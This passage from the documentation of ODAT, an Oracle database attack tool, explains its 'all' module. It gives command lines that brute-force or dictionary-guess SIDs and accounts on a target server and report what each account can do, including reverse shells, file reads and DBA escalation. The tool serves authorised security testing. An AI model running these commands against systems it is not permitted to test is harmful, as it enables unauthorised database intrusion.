##  *all* module

The *all* module allows you to run all modules (depends on options that you have purchased).

It is useful __when you want to known what you can do on a database server (with a valid SID or no, with a valid Oracle account or no)__.

* run all ODAT modules on the 192.168.142.73 Oracle database server listening on the 1521 port:
```bash
./odat.py all -s 192.168.142.73 -p 1521
```
ODAT will search valid SID.
It will search valid Oracle accounts on each Oracle Instance (SID) found. You can specify an option for credentials (see *--accounts-file*, *--accounts-files*, *--login-as-pwd*).
For each valid account on each valid instance (SID), it will give you what each user can do (e.g. reverse shell, read files, become DBA).

* If you known a SID (ex: *ORCL*):
```bash
./odat.py all -s 192.168.142.73 -p 1521 -d ORCL
```

* If you don't known a SID, you will can give the number of character maximum and the charset to use (for the brute force attack) and the file containing SID (for the dictionary attack):
```bash
./odat.py all -s 192.168.142.73 -p 1521 --sids-max-size=3 --sid-charset='abc' --accounts-file=accounts.txt
```

* If you known a SID (ex: *ORCL*) and an account (*SYS/password*):
```bash
./odat.py all -s $SERVER -p $PORT -d $SID -U $USER -P $PASSWORD
```